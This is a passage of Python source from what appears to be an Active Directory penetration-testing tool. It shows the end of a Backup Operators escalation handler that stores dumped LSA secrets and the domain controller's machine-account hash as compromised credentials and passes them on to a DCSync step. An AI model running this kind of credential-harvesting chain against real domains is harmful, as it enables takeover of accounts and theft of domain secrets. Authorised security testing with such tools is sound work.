        # prompt_for_user_privs_after=True: fail-safe for hidden DAs in service
        # accounts with custom names (svc_eng_admin, dom_admin_03, etc.) that
        # the terminal attack-path check would not flag as direct_compromise.
        # The cost is one extra adminCount LDAP query per non-DA secret; the
        # session dedup guard + the "DA already captured" short-circuit in
        # _offer_machine_account_dump_fallback prevent any cascade redundancy.
        _SKIP_LSA = {"$MACHINE.ACC", "DPAPI_SYSTEM(machine)", "DPAPI_SYSTEM(user)"}
        for secret in result.lsa_secrets:
            if secret.plaintext and secret.name not in _SKIP_LSA:
                shell.add_credential(domain, secret.name, secret.plaintext,
                                     prompt_for_user_privs_after=True,
                                     credential_origin="backup_operators")

        # Machine account hash + AES keys (centralised via persist_machine_account_credential).
        from adscan_internal.cli.machine_account_persist import persist_machine_account_credential

        persist_machine_account_credential(
            shell,
            domain=domain,
            machine_account=machine_account,
            nt_hash=machine_nt_hash,
            kerberos_password=result.machine_account_kerberos_password,
            dc_hostname=dc_hostname_final,
            trusted_manual_validation=True,
            ensure_fresh_kerberos_ticket=False,
            prompt_for_user_privs_after=True,
            credential_origin="backup_operators",
        )

        # Promote the recovered DC machine-account credential into the
        # attack-path execution context so the dispatch can hand it off to the
        # next step (e.g. DCSync runs as the DC machine account). Mirrors the
        # roasting / ACE handlers: the source records the outcome, the dispatch
        # calls _apply_execution_outcome_context_handoff on it.
        if machine_nt_hash:
            set_last_execution_outcome(
                shell,
                {
                    "key": "user_credential_obtained",
                    "compromised_user": machine_account,
                    "credential": machine_nt_hash,
                    "credential_type": "nt_hash",
                    "source_action": "BackupOperatorEscalation",
                },
            )

        return True

    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error("Backup Operators escalation encountered an error.")
        _update_backup_ops_da_edge(shell, domain=domain, status="failed",
                                   notes={"reason": "exception"})
        update_active_step_status(shell, domain=domain, status="failed",
                                  notes={"reason": "exception"})
        return False


__all__ = [
    "read_backup_ops_exercised_notes",
    "record_backup_ops_discovered",
    "offer_backup_operators_escalation",
    "handle_backup_ops_sysvol_cleanup",
]
